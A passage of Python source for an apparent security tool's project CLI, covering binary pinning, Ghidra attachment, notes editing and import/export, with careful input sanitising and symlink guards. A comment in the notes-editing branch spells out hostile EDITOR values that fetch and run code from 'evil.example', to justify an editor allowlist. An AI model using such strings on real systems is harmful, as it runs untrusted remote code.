                        _out.rmdir()
                    sys.exit(1)
            p = mgr.create(args.name, args.target,
                           description=args.description,
                           output_dir=args.output_dir,
                           binaries=getattr(args, "binary", None))
            # Echo registry round-trip values defensively — the same
            # fields render from imported archives elsewhere, and the
            # print surface should not depend on create's validation.
            _pname = sanitise_for_terminal(p.name, max_len=120)
            if not _URL_SCHEME_RE.match(args.target):
                access = os.R_OK | (os.X_OK if Path(args.target).is_dir() else 0)
                if not os.access(args.target, access):
                    print(_problem(f"Warning: project created but target is missing or unreadable: {args.target}. "
                                   "Check the saved path.", f"status {_pname}"), file=sys.stderr)
            print(f"Created project '{_pname}' → "
                  f"{sanitise_for_terminal(str(p.output_dir), max_len=256)}")
            # Creation activates for the creating session and bumps the
            # last-activated default — binding
            # first, bookmark second, same discipline as `use`.
            from .sessions import bind_session, resolve_session_pid
            _bound_msg = None
            if resolve_session_pid() is not None:
                if bind_session(p.name, seeded_by="create") is not None:
                    _bound_msg = ("  Active for this session; new "
                                  "sessions will default to it.")
                else:
                    _bound_msg = (
                        f"  WARNING: session binding failed — this "
                        f"session still follows its previous project. "
                        f"Retry with 'raptor project use {p.name}'. "
                        f"New sessions will default to it.")
            else:
                _bound_msg = ("  New sessions will default to it "
                              "(no session — no binding recorded).")
            try:
                mgr.set_active(p.name)
            except OSError as e:
                print(f"  WARNING: could not update the last-activated "
                      f"default ({e}) — new sessions will NOT default "
                      f"to '{_pname}'.")
            else:
                print(_bound_msg)
            _p_binaries = getattr(p, "binaries", None) or []
            if _p_binaries:
                print("  binaries: "
                      f"{sanitise_for_terminal(', '.join(_p_binaries), max_len=512)}")
            # Print the catalog tuning block AFTER the create
            # confirmation — operator sees what RAPTOR will use as
            # defaults when /scan, /agentic, /codeql etc. run on
            # this project. Strictly informational; per-command
            # flags (--policy-groups, --prefer) still override at
            # run time.
            if _detected_entry is not None:
                for line in _format_project_tuning(_detected_entry):
                    print(line)

        elif args.subcommand == "binary":
            from core.json import save_json
            # list / clear don't take a path — if the operator wrote
            # ``binary list <project>`` the project name lands in
            # ``args.path``. Swap it.
            if (args.action in ("list", "clear")
                    and args.path and not args.name):
                args.name, args.path = args.path, None
            name = args.name or _get_active_project()
            if not name:
                print(_missing_project())
                return 1
            p = mgr.load(name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(name))
                return 1
            project_file = mgr.projects_dir / f"{name}.json"
            if args.action == "list":
                if not p.binaries:
                    print(f"Project '{name}': no binaries declared.")
                else:
                    print(f"Project '{name}' binaries ({len(p.binaries)}):")
                    # Persisted paths arrive via project-import zips
                    # too — same defang as the list view's fields.
                    for b in p.binaries:
                        witness = (getattr(p, "binary_witnesses", None)
                                   or {}).get(str(b))
                        # Witness strings ride project-import zips too
                        # — defang the excerpt like the path.
                        tag = (f"sha256 "
                               f"{sanitise_for_terminal(witness[:12])}…"
                               if witness
                               else "no content witness — re-add to "
                                    "pin (enrichment-only until then)")
                        print(f"  {sanitise_for_terminal(str(b), max_len=256)}"
                              f"  [{tag}]")
            elif args.action == "add":
                if not args.path:
                    print(_problem("add requires a <path> argument", f"help {args.subcommand}"))
                    return 1
                resolved_path = Path(
                    _caller_relative(args.path)
                    or args.path).expanduser().resolve()
                resolved = str(resolved_path)
                # Content witness: the add is a trust assertion about
                # the BYTES at this path right now — persisted-store
                # binaries drive `absent`-verdict hard-suppression on
                # every later run, and the path may sit inside a run
                # dir's write grant (the env-build persist hint points
                # there). Pin sha256 here; the oracle load seam
                # re-verifies fd-honestly and DEMOTES a changed file
                # out of suppression authority. Hash OUTSIDE the
                # project-file lock — the lock guards the registry
                # write, not the binary, and a multi-GB debug binary
                # must not hold it.
                #
                # ONE gated open carries existence check + regularity
                # check + digest (fstat on the OPENED fd, hash of the
                # same fd via sha256_fileobj) — a separate is_file()
                # probe followed by a by-name hash spanned a swap
                # window in which the checked file and the hashed
                # file could differ. resolve() above fixes the store
                # KEY; O_NOFOLLOW on the resolved name means anything
                # swapped in behind the resolve refuses (ELOOP)
                # instead of silently minting a witness for a file
                # the check never saw.
                from core.hash import sha256_fileobj
                from core.source import open_regular_gated
                try:
                    with preserving_stream_error(open_regular_gated(
                            resolved_path,
                            follow_symlinks=False)) as pin:
                        digest = sha256_fileobj(pin)  # type: ignore[arg-type]
                except (FileNotFoundError, NotADirectoryError,
                        ValueError):
                    # Reject at add-time so the operator sees the typo
                    # NOW, not silently weeks later when the scan
                    # produces no binary-oracle evidence (adversarial
                    # review P1-D-2). ValueError = opened but not a
                    # regular file (directory, FIFO, device).
                    print(_red(
                        f"add: path does not exist or is not a file: "
                        f"{args.path} (resolved to {resolved_path})"
                    ))
                    return 1
                except OSError as exc:
                    # Unreadable — or ELOOP from a symlink raced in
                    # behind the resolve.
                    print(_red(
                        f"add: cannot read {resolved} for content "
                        f"pinning ({exc}) — not added"))
                    return 1
                # RMW under the project-file lock (re-load inside it)
                # so a concurrent mutator's write isn't dropped.
                from .project import project_file_lock
                with project_file_lock(project_file):
                    p = mgr.load(name)  # type: ignore[assignment]
                    if not p:
                        print(_missing_project(name))
                        return 1
                    if resolved in p.binaries:
                        if p.binary_witnesses.get(resolved) == digest:
                            print(f"Already present: {resolved}")
                        else:
                            # Re-add = re-assertion: the operator
                            # rebuilt (or is upgrading a pre-witness
                            # entry) and re-pins the current bytes.
                            p.binary_witnesses[resolved] = digest
                            save_json(project_file, p.to_dict())
                            print(_green(
                                f"Witness refreshed: {resolved} "
                                f"(sha256 {digest[:12]}…)"))
                    else:
                        p.binaries.append(resolved)
                        p.binary_witnesses[resolved] = digest
                        save_json(project_file, p.to_dict())
                        print(_green(f"Added: {resolved} "
                                     f"(pinned sha256 {digest[:12]}…)"))
            elif args.action == "remove":
                if not args.path:
                    print(_problem("remove requires a <path> argument", f"help {args.subcommand}"))
                    return 1
                resolved = str(Path(args.path).resolve())
                from .project import project_file_lock
                with project_file_lock(project_file):
                    p = mgr.load(name)  # type: ignore[assignment]
                    if not p:
                        print(_missing_project(name))
                        return 1
                    if resolved not in p.binaries:
                        print(f"Not present: {resolved}")
                        return 1
                    else:
                        p.binaries.remove(resolved)
                        p.binary_witnesses.pop(resolved, None)
                        save_json(project_file, p.to_dict())
                        print(_green(f"Removed: {resolved}"))
            elif args.action == "clear":
                from .project import project_file_lock
                with project_file_lock(project_file):
                    p = mgr.load(name)  # type: ignore[assignment]
                    if not p:
                        print(_missing_project(name))
                        return 1
                    p.binaries = []
                    p.binary_witnesses = {}
                    save_json(project_file, p.to_dict())
                print(_green(f"Cleared binaries for '{name}'"))

        elif args.subcommand == "ghidra":
            import re as _re
            from core.json import save_json
            # C0 controls + DEL + CSI + bidi overrides/isolates
            # (raptor-ghidra strips the same set, minus tab/newline
            # which its decompilation output keeps) — bidi characters
            # can visually reverse a printed path, disguising WHICH
            # .gpr is attached.
            _strip_ctrl = lambda t: _re.sub(  # noqa: E731
                "[\x00-\x1f\x7f\x9b"
                "\u202a-\u202e\u2066-\u2069]",
                "", str(t))
            # list / clear don't take a path — same positional shuffle
            # as the binary handler.
            if (args.action in ("list", "clear")
                    and args.path and not args.name):
                args.name, args.path = args.path, None
            name = args.name or _get_active_project()
            if not name:
                print(_missing_project())
                return 1
            gproj = mgr.load(name)
            if not gproj:
                print(_missing_project(name))
                return 1
            project_file = mgr.projects_dir / f"{name}.json"
            if args.action == "list":
                if not gproj.ghidra_projects:
                    print(f"Project '{name}': no Ghidra projects "
                          "attached.")
                else:
                    print(f"Project '{name}' attached Ghidra projects "
                          f"({len(gproj.ghidra_projects)}):")
                    for g in gproj.ghidra_projects:
                        marker = "" if Path(g).is_file() else "  (missing)"
                        # Length-bounded: a hand-corrupted registry
                        # entry must not emit a multi-MB echo line.
                        shown = _strip_ctrl(g)
                        if len(shown) > 500:
                            shown = shown[:500] + "…"
                        print(f"  {shown}{marker}")
            elif args.action == "add":
                if not args.path:
                    print(_problem("add requires a <path.gpr> argument", f"help {args.subcommand}"))
                    return 1
                if any(ord(c) < 0x20 or c == "\x7f" or c == "\x9b"
                       or "\u202a" <= c <= "\u202e"
                       or "\u2066" <= c <= "\u2069"
                       for c in str(args.path)):
                    # Same class as library attach(): C0/C1 controls
                    # plus bidi overrides/isolates, which visually
                    # reverse the echoed path.
                    print(_red("add: control characters in the .gpr "
                               "path — refused (status/list surfaces "
                               "echo the stored path)"))
                    return 1
                # _caller_relative: a relative path means "relative
                # to the OPERATOR's shell", not the RAPTOR repo dir
                # the launcher moved cwd to (the same D18-class rule
                # every other path-taking subcommand applies).
                resolved_path = Path(
                    _caller_relative(args.path)
                    or args.path).expanduser().resolve()
                if (resolved_path.suffix != ".gpr"
                        or not resolved_path.is_file()):
                    # Reject at add-time so the operator sees the typo
                    # NOW, not weeks later as silently-empty review
                    # context (same rule as binary add).
                    print(_red(
                        f"add: not an existing .gpr file: {args.path} "
                        f"(resolved to {resolved_path})"
                    ))
                    return 1
                resolved = str(resolved_path)
                from .project import project_file_lock
                with project_file_lock(project_file):
                    gproj = mgr.load(name)
                    if not gproj:
                        print(_missing_project(name))
                        return 1
                    if resolved in gproj.ghidra_projects:
                        print(f"Already attached: {_strip_ctrl(resolved)}")
                    else:
                        gproj.ghidra_projects.append(resolved)
                        save_json(project_file, gproj.to_dict())
                        print(_green(f"Attached: {_strip_ctrl(resolved)}"))
                        print("  Run 'raptor-ghidra attach' to import "
                              "and cache its database — runs read the "
                              "CACHE only (no unprompted import of "
                              "the bundle).")
            elif args.action == "remove":
                if not args.path:
                    print(_problem("remove requires a <path.gpr> argument", f"help {args.subcommand}"))
                    return 1
                resolved = str(Path(
                    _caller_relative(args.path)
                    or args.path).expanduser().resolve())
                from .project import project_file_lock
                with project_file_lock(project_file):
                    gproj = mgr.load(name)
                    if not gproj:
                        print(_missing_project(name))
                        return 1
                    # Match the raw form too (parity with library
                    # detach()): legacy or hand-edited registrations
                    # may be stored unresolved.
                    keep = [g for g in gproj.ghidra_projects
                            if g != resolved and g != str(args.path)]
                    if len(keep) == len(gproj.ghidra_projects):
                        print(f"Not attached: {_strip_ctrl(resolved)}")
                        return 1
                    else:
                        gproj.ghidra_projects = keep
                        save_json(project_file, gproj.to_dict())
                        print(_green(f"Detached: {_strip_ctrl(resolved)}"))
            elif args.action == "clear":
                from .project import project_file_lock
                with project_file_lock(project_file):
                    gproj = mgr.load(name)
                    if not gproj:
                        print(_missing_project(name))
                        return 1
                    gproj.ghidra_projects = []
                    save_json(project_file, gproj.to_dict())
                print(_green(f"Detached all Ghidra projects for "
                             f"'{name}'"))

        elif args.subcommand == "graph":
            return _handle_graph(mgr, args)

        elif args.subcommand == "ledger":
            return _handle_ledger(mgr, args)

        elif args.subcommand in ("trust", "untrust"):
            _handle_trust(mgr, args)

        elif args.subcommand in ("set", "unset", "get"):
            with _session_refusal_shown():
                _handle_settings(mgr, args)

        elif args.subcommand == "threat-model":
            return _handle_threat_model(mgr, args)

        elif args.subcommand == "sessions":
            _print_sessions(mgr)

        elif args.subcommand == "list":
            projects = mgr.list_projects()
            if not projects:
                print("No projects.")
                return 0
            # Two layers, two markers: * = this session's binding
            # (layered resolution), > = the last-activated default
            # (raw bookmark). They can legitimately differ.
            binding = mgr.get_active()
            bookmark = _read_bookmark(mgr)
            max_name = max(len(p.name) for p in projects)
            col = max(max_name + 2, 12)
            any_marker = False
            for p in projects:
                if p.name == binding:
                    marker = "* "
                elif p.name == bookmark:
                    marker = "> "
                else:
                    marker = "  "
                any_marker = any_marker or marker != "  "
                # description/target may arrive via a project-import
                # zip — defang terminal escapes like every other
                # untrusted-content print surface.
                desc = sanitise_for_terminal(p.description or "", max_len=60)
                desc = f"  {desc}" if desc else ""
                tgt = sanitise_for_terminal(str(p.target or ""), max_len=120)
                print(f"{marker}{p.name:<{col}s}{desc:30s}  {tgt}")
            if any_marker:
                print("  (* this session's project; "
                      "> last-activated default)")

        elif args.subcommand == "status":
            name = args.name or _get_active_project()
            if not name:
                note = _legacy_binding_note()
                if note:
                    print(note)
                print(_missing_project())
                return 1
            p = mgr.load(name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(name))
                return 1
            _print_layer_header(mgr, name)
            _print_status(p)

        elif args.subcommand == "coverage":
            name = args.name or _get_active_project()
            if not name:
                print(_missing_project())
                return 1
            p = mgr.load(name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(name))
                return 1
            result = _print_coverage(p, detailed=args.detailed, fail_under=args.fail_under)
            if result is False:
                sys.exit(1)

        elif args.subcommand == "provenance":
            name = args.name or _get_active_project()
            if not name:
                print(_missing_project())
                return 1
            p = mgr.load(name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(name))
                return 1
            _print_provenance(p)

        elif args.subcommand == "show":
            name = args.name or _get_active_project()
            if not name:
                print(_missing_project())
                return 1
            p = mgr.load(name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(name))
                return 1
            return _print_run_provenance(p, args.run)

        elif args.subcommand == "findings":
            name = args.name or _get_active_project()
            if not name:
                print(_missing_project())
                return 1
            p = mgr.load(name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(name))
                return 1
            _print_findings(p, detailed=args.detailed)

        elif args.subcommand == "annotations":
            name = args.name or _get_active_project()
            if not name:
                print(_missing_project())
                return 1
            p = mgr.load(name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(name))
                return 1
            return _print_annotations(
                p,
                status_filter=args.status,
                source_filter=args.source,
                file_filter=args.file,
                cwe_filter=args.cwe,
                rule_id_filter=args.rule_id,
                grep=args.grep,
                since=args.since,
            )

        elif args.subcommand == "use":
            if args.name is None:
                # No argument — report BOTH layers, labelled.
                from .sessions import resolve_session_pid, session_binding
                binding, state = session_binding()
                bookmark = _read_bookmark(mgr)
                if state == "bound":
                    if mgr.load(binding) is None:  # type: ignore[arg-type]
                        # Same existence vet get_active applies: the
                        # bound project was deleted from elsewhere.
                        print(f"Session project: none (bound project "
                              f"'{binding}' no longer exists — "
                              f"re-bind with 'raptor project use "
                              f"<name>')")
                    else:
                        print(f"Session project: {binding}")
                elif state == "none":
                    print("Session project: none (explicitly cleared)")
                elif state == "legacy":
                    # Legacy-grammar names carry no control chars by
                    # construction; sanitise anyway — display surface.
                    print(f"Session project: none (binding names legacy "
                          f"project "
                          f"'{sanitise_for_terminal(binding or '', max_len=80)}'"
                          f" — no longer a valid name; rename or delete "
                          f"it via 'raptor project rename|delete')")
                elif resolve_session_pid() is not None:
                    print("Session project: (follows the last-activated "
                          "default — no binding recorded)")
                else:
                    print("Session project: (no session — bare shell)")
                print(f"Last-activated default: "
                      f"{sanitise_for_terminal(bookmark, max_len=120) if bookmark else '(none)'}")
                return 0
            if args.name == "none":
                from .sessions import bind_session, resolve_session_pid
                if resolve_session_pid() is not None:
                    if bind_session(None) is None:
                        print("WARNING: could not record the "
                              "bound-to-none binding — this session "
                              "still follows its previous project. "
                              "Retry 'raptor project none'.")
                        return 1
                    prev_default = _read_bookmark(mgr)
                    default_note = (
                        f"Last-activated default "
                        f"('{sanitise_for_terminal(prev_default, max_len=120)}') "
                        f"unchanged — new sessions "
                        f"still start on it."
                        if prev_default else
                        "No last-activated default is set."
                    )
                    print(f"Session project cleared. {default_note}")
                else:
                    # Bare shell: act on the last-activated default,
                    # loudly labelled.
                    prev = mgr.get_active()
                    mgr.set_active(None)
                    print("(no session — acting on the last-activated "
                          "default)")
                    if prev:
                        print(f"Cleared last-activated default: {prev}")
                    else:
                        print("No last-activated default was set.")
                return 0
            p = mgr.load(args.name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(args.name))
                return 1
            if p.expires_at:
                # Operator override for machine-project auto-expiry:
                # explicitly choosing the project makes it
                # operator-owned — clear the marker so it cannot
                # expire out from under them. Locked RMW on a FRESH
                # load: the unlocked stale-snapshot save raced other
                # mutators and clobbered their writes wholesale.
                with mgr._mutation_lock(p.name):
                    fresh = mgr.load(p.name)
                    if fresh is not None and fresh.expires_at:
                        fresh.expires_at = ""
                        mgr._save(fresh)
                print(
                    f"  note: cleared auto-expiry marker on "
                    f"'{p.name}' — explicit use makes it "
                    f"operator-owned"
                )
            # Binding FIRST, bookmark second. Success message only
            # after both writes.
            from .sessions import (
                awareness_lines,
                bind_session,
                resolve_session_pid,
                session_binding,
            )
            prev_binding, prev_state = session_binding()
            in_session = resolve_session_pid() is not None
            _own_pid = (bind_session(args.name, seeded_by="use")
                        if in_session else None)
            mgr.set_active(args.name)
            if in_session and _own_pid is None:
                print(f"WARNING: session binding failed — this session "
                      f"still follows its previous project. Retry "
                      f"'raptor project use {p.name}'. Last-activated "
                      f"default updated — new sessions will start on "
                      f"'{p.name}'.")
            elif in_session:
                was = (prev_binding if prev_state == "bound"
                       else "none" if prev_state in ("none", "legacy")
                       else "unset")
                print(f"Session now on '{p.name}' (was: {was}). "
                      f"Last-activated default updated — new sessions "
                      f"will start on '{p.name}'.")
            else:
                try:
                    from .sessions import read_sessions
                    _n = len(read_sessions(prune=False))
                except Exception:  # noqa: BLE001 — count is decorative
                    _n = 0
                print(f"(no session — acting on the last-activated "
                      f"default; {_n} live session(s) keep their "
                      f"bindings — switch inside a session with "
                      f"/project use)")
                # target/name may arrive via a project-import zip —
                # the list lane sanitises the same fields (:1039).
                print(f"Last-activated default: "
                      f"{sanitise_for_terminal(p.name, max_len=120)} "
                      f"({sanitise_for_terminal(str(p.target or ''), max_len=256)})")
            print(f"  Output dir: {p.output_dir}")
            # Session-awareness (advisory, never lock-based): project
            # switch is one of exactly two places this line surfaces —
            # the other is launcher startup. Contention messages never
            # repeat it.
            for _line in awareness_lines(args.name, exclude_pid=_own_pid):
                print(f"  note: {_line}")
            if in_session and _own_pid is None:
                return 1

        elif args.subcommand == "delete":
            p = mgr.load(args.name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(args.name))
                return 1
            if args.purge and not args.yes and p.output_path.exists():
                # See `core/project/clean.py` for the os.walk +
                # followlinks=False rationale; same symlink-loop /
                # cross-tree-stat hazard applies here.
                size = 0
                for root, _dirs, files in os.walk(p.output_path, followlinks=False):
                    for fname in files:
                        fp = Path(root) / fname
                        try:
                            st = fp.stat()
                        except OSError:
                            continue
                        if not fp.is_symlink():
                            size += st.st_size
                if size >= 1024 * 1024:
                    size_str = f"{size / 1024 / 1024:.1f}MB"
                elif size >= 1024:
                    size_str = f"{size / 1024:.1f}KB"
                else:
                    size_str = f"{size}B"
                print(f"This will delete {args.name} and its output ({size_str})")
                if not _confirm("Proceed? [y/N] "):
                    print("Cancelled.")
                    return 1
            output_dir = p.output_dir
            with _session_refusal_shown():
                mgr.delete(args.name, purge=args.purge,
                           force=getattr(args, "force", False))
            if args.purge:
                print(f"Deleted project '{args.name}' and its output")
            else:
                print(f"Deleted project '{args.name}' (output retained at {output_dir})")

        elif args.subcommand == "rename":
            with _session_refusal_shown():
                mgr.rename(args.old, args.new,
                           force=getattr(args, "force", False))
            print(f"Renamed '{args.old}' → '{args.new}'")

        elif args.subcommand == "notes":
            sources = bool(args.text) + (args.file is not None) + bool(getattr(args, "edit", False))
            if sources > 1:
                print(_problem("Specify only one of: text, --file, --edit", "help notes"))
                return 1
            if args.file is not None:
                p = mgr.load(args.name)  # type: ignore[assignment]
                if not p:
                    print(_missing_project(args.name))
                    return 1
                # Preserve the final component for the symlink check.
                path = Path(os.environ.get("RAPTOR_CALLER_DIR", ".")) / args.file
                if not path.exists():
                    print(_problem(f"File not found: {args.file}", "help notes"))
                    return 1
                # Symlink + size guard. Pre-fix path.read_text() would
                # follow a symlink (operator points args.file at
                # /etc/passwd or /dev/zero) and slurp the entire file
                # into RAM with no cap. Notes are short prose; 1 MiB
                # is generous. Refuse symlinks outright — the legit
                # use case is "pass a regular text file".
                if path.is_symlink():
                    print(_problem(f"Refusing symlinked notes file: {args.file}", "help notes"))
                    return 1
                try:
                    if not path.is_file():
                        print(_problem(f"Expected a regular notes file: {args.file}", "help notes"))
                        return 1
                    size = path.stat().st_size
                except OSError as e:
                    print(_problem(f"Cannot stat {args.file}: {e}", "help notes"))
                    return 1
                _NOTES_MAX_BYTES = 1 * 1024 * 1024
                if size > _NOTES_MAX_BYTES:
                    print(_problem(
                        f"Notes file exceeds {_NOTES_MAX_BYTES}-byte cap "
                        f"(got {size}). Trim before passing.", "help notes"
                    ))
                    return 1
                try:
                    notes = path.read_text(encoding="utf-8")
                except UnicodeDecodeError as exc:
                    raise ValueError("Notes must be a UTF-8 text file.") from exc
                mgr.update_notes(args.name, notes.strip())
                print("Notes updated.")
            elif getattr(args, "edit", False):
                if not os.isatty(0):
                    print("--edit requires an interactive terminal. Use --file or pass text directly.")
                    return 1
                import shlex
                import subprocess
                p = mgr.load(args.name)  # type: ignore[assignment]
                if not p:
                    print(_missing_project(args.name))
                    return 1
                editor = os.environ.get("EDITOR", os.environ.get("VISUAL", "vi"))
                # Validate $EDITOR / $VISUAL: must resolve to an
                # executable file. Pre-fix `shlex.split(editor)`
                # accepted ANY string, so an attacker (or a
                # malicious .bashrc / .zshenv installed by a
                # supply-chain attack on shell config) could set
                # `EDITOR='vi; curl evil.example|sh; vi'` —
                # shlex.split honours quoting but a multi-token
                # expansion still results in subprocess.run
                # executing each token in sequence (well, only
                # the first as argv[0] — but `EDITOR='vi -c
                # ":!curl evil|sh"'` works perfectly fine because
                # it's a legitimate-looking vi argument that vi
                # will execute). The shell-meta hijack vector is
                # real for editors that interpret command-line
                # arguments as commands (vim's `-c`, emacs's
                # `--eval`, nano's `-r` with crafted file).
                #
                # Reject editor strings containing shell-meta
                # characters that aren't valid in canonical editor
                # invocations. Allowlist editor command names to
                # the canonical set; reject otherwise (operator
                # can use the printed message to override
                # explicitly).
                _SAFE_EDITOR_NAMES = {
                    "vi", "vim", "nvim", "nano", "emacs", "code",
                    "subl", "atom", "ed", "ex", "joe", "mg",
                }
                # Extra argv tokens are allowlist-verified too: the
                # basename check alone still executed
                # EDITOR='vim -c ":!cmd"' — vim runs the -c argument
                # as a command (the exact vector described above).
                # Only argument-free blocking-wait flags pass; any
                # other token refuses the launch.
                _SAFE_EDITOR_ARGS = {"-w", "--wait"}
                editor_argv = shlex.split(editor)
                editor_basename = os.path.basename(editor_argv[0]) if editor_argv else ""
                if editor_basename not in _SAFE_EDITOR_NAMES:
                    print(
                        f"Refusing to launch editor: {editor_basename!r} "
                        f"not in allowlist {sorted(_SAFE_EDITOR_NAMES)}. "
                        "Set $EDITOR to a recognised editor (vi/vim/nvim/"
                        "nano/emacs/code/subl/atom) and try again.",
                        file=sys.stderr,
                    )
                    return 1
                bad_args = [a for a in editor_argv[1:]
                            if a not in _SAFE_EDITOR_ARGS]
                if bad_args:
                    print(
                        f"Refusing to launch editor: argument(s) "
                        f"{bad_args!r} not in the editor-argument "
                        f"allowlist {sorted(_SAFE_EDITOR_ARGS)}. Set "
                        "$EDITOR to the bare editor name (flags like "
                        "vim's -c execute arbitrary commands).",
                        file=sys.stderr,
                    )
                    return 1
                with temporary_text(p.notes or "", prefix="raptor-notes-", suffix=".md",
                                    strict_cleanup=False) as notes_path:
                    tf_path = str(notes_path)
                    # Operator-launched editor invocation. The
                    # ``EDITOR`` env var is the operator's own
                    # choice; if it's compromised they have bigger
                    # problems than RAPTOR launching it.
                    # nosemgrep: python.lang.security.audit.dangerous-subprocess-use-tainted-env-args.dangerous-subprocess-use-tainted-env-args
                    result = subprocess.run(editor_argv + [tf_path], check=False)
                    if result.returncode != 0:
                        print(_problem("Editor exited with error. Notes unchanged.", "help notes"))
                        return 1
                    new_notes = Path(tf_path).read_text(encoding="utf-8").strip()
                    mgr.update_notes(args.name, new_notes)
                    print("Notes updated.")
            elif args.text:
                mgr.update_notes(args.name, args.text)
                print("Notes updated.")
            else:
                p = mgr.load(args.name)  # type: ignore[assignment]
                if p:
                    # Notes are free text set via /project set —
                    # escape control bytes, keep line structure.
                    from core.security.log_sanitisation import (
                        escape_nonprintable,
                    )
                    print(escape_nonprintable(p.notes, preserve_newlines=True)
                          if p.notes else "(no notes)")
                else:
                    print(_missing_project(args.name))
                    return 1

        elif args.subcommand == "add":
            added = mgr.add_directory(args.name,
                                       _caller_relative(args.directory),  # type: ignore[arg-type]
                                       target=_caller_relative(args.target),
                                       output_dir=args.output_dir)
            if added:
                print(f"Added {added} run(s) to project '{args.name}' "
                      "(journal index + coverage projections re-run)")
            else:
                print(f"No new runs added (already present, target mismatch, "
                      f"or none found in {args.directory})")
                return 1

        elif args.subcommand == "adopt":
            target = _caller_relative(args.target)
            if not target and not mgr.load(args.name):
                for candidate in args.runs:
                    target = mgr.adopt_target_for(candidate)
                    if target:
                        # Inferred from run-dir metadata (child-writable).
                        print(f"Target inferred from run metadata: "
                              f"{sanitise_for_terminal(str(target), max_len=256)}")
                        break
                if not target:
                    print(_problem("No project by that name, no --target, and no run "
                                   "records a target — pass --target explicitly.", "help adopt"))
                    return 1
            existed_before = mgr.load(args.name) is not None
            total = 0
            for candidate in args.runs:
                total += mgr.add_directory(args.name, candidate, target=target)
            if total:
                print(f"Adopted {total} run(s) into project '{args.name}' "
                      "(journal index + coverage projections re-run)")
                if not existed_before:
                    # Adopt-that-creates activates for THIS SESSION
                    # only — the machine-wide default is not moved
                    # (same session-only semantics as launch-time
                    # auto-detect; /project use bumps the bookmark).
                    from .sessions import bind_session, resolve_session_pid
                    if resolve_session_pid() is not None:
                        if bind_session(args.name,
                                        seeded_by="adopt") is not None:
                            print(f"  Active for this session "
                                  f"(last-activated default unchanged).")
                # Binary-lane steer — adopt-time twin of smart
                # create. Only fires when the resolved target is
                # binary-dominant (compiled artifacts, no
                # substantial source tree); every other target
                # keeps adopt's existing output byte-for-byte.
                if target:
                    _entry = _detect_target_type(str(target))
                    if _entry is not None and _entry.name == "binary":
                        for line in _format_project_tuning(_entry):
                            print(line)
            else:
                print("No runs adopted (already present, target mismatch, "
                      "or no run directories found)")
                return 1

        elif args.subcommand == "remove":
            mgr.remove_run(args.name, args.run, to_path=args.to,
                           force=getattr(args, "force", False))
            print(f"Removed '{args.run}' from project '{args.name}'")

        elif args.subcommand == "correlate":
            name = args.name or _get_active_project()
            if not name:
                print(_missing_project())
                return 1
            p = mgr.load(name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(name))
                return 1
            _do_correlate(p, json_out=args.json_out)

        elif args.subcommand == "diff":
            from .diff import diff_runs
            p = mgr.load(args.name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(args.name))
                return 1
            dir1 = p.output_path / args.run1
            dir2 = p.output_path / args.run2
            if not dir1.is_dir():
                print(_problem(f"Run not found: {args.run1}", "help show"))
                return 1
            if not dir2.is_dir():
                print(_problem(f"Run not found: {args.run2}", "help show"))
                return 1
            result = diff_runs(dir1, dir2)
            print(f"Diff: {args.run1} (baseline) → {args.run2}")
            _print_diff(result)

        elif args.subcommand == "annotations-diff":
            from .annotations_diff import diff_annotations, format_diff
            name = args.name or _get_active_project()
            if not name:
                print(_missing_project())
                return 1
            p = mgr.load(name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(name))
                return 1
            dir1 = p.output_path / args.run_a
            dir2 = p.output_path / args.run_b
            if not dir1.is_dir():
                print(_problem(f"Run not found: {args.run_a}", "help annotations-diff"))
                return 1
            if not dir2.is_dir():
                print(_problem(f"Run not found: {args.run_b}", "help annotations-diff"))
                return 1
            result = diff_annotations(dir1, dir2)
            print(format_diff(result), end="")

        elif args.subcommand == "report":
            name = args.name or _get_active_project()
            if not name:
                print(_missing_project())
                return 1
            p = mgr.load(name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(name))
                return 1
            from .report import generate_project_report
            from core.reporting.options import options_from_args
            stats = generate_project_report(p, report_options=options_from_args(args), baseline=args.baseline, stream=sys.stdout)
            print(f"Report generated: {stats.get('report_dir', p.output_path / '_report')}")
            if stats.get("findings_dir"):
                print(f"  Findings directory: {stats['findings_dir']}")
            print(f"  Merged findings: {stats['findings']}")
            if stats.get("annotations") is not None:
                print(f"  Annotations: {stats['annotations']}")
            if stats.get("provenance_markdown"):
                print(f"  Provenance: {stats['provenance_markdown']}")
            if stats.get("reporting_errors"):
                sys.exit(1)

        elif args.subcommand == "export":
            from .export import export_project
            p = mgr.load(args.name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(args.name))
                return 1
            p.sweep_stale_runs(keep_latest=True)
            project_json = mgr.projects_dir / f"{args.name}.json"
            result = export_project(p.output_path, Path(args.path),
                                    project_json_path=project_json,
                                    force=args.force)
            print(f"Exported to {result['path']}")
            print(f"  sha256: {result['sha256']}")

        elif args.subcommand == "import":
            from core.hash import sha256_file

            from .export import import_project
            zip_path = Path(args.path)
            if args.sha256:
                actual = sha256_file(zip_path)
                if actual != args.sha256.lower():
                    print(_problem(f"Hash mismatch: expected {args.sha256.lower()}, got {actual}. "
                                   "Verify the archive with its sender.", "help import"), file=sys.stderr)
                    sys.exit(1)
            with _session_refusal_shown():
                result = import_project(zip_path, mgr.projects_dir,
                                        force=args.force)
            print(f"Imported project '{result['name']}'")
            print("  Note: the archive's target path is stamped "
                  "target-provenance=imported; no-path commands will "
                  "refuse to default to it until you confirm with "
                  "'/project set target-provenance operator' (or pass "
                  "a target path explicitly).")
            for field, label in (("orphaned_output", "previous output"),
                                 ("retained_backup", "output recovery backup"),
                                 ("retained_registry_backup", "registration recovery backup")):
                if result.get(field):
                    print(f"  Note: {label} retained at {sanitise_for_terminal(result[field])}")

        elif args.subcommand == "clean":
            name = args.name or _get_active_project()
            if not name:
                print(_missing_project())
                return 1
            p = mgr.load(name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(name))
                return 1
            return _do_clean(p, args.keep, args.dry_run, args.yes, dedup=args.dedup)

        elif args.subcommand == "merge":
            name = args.name or _get_active_project()
            if not name:
                print(_missing_project())
                return 1
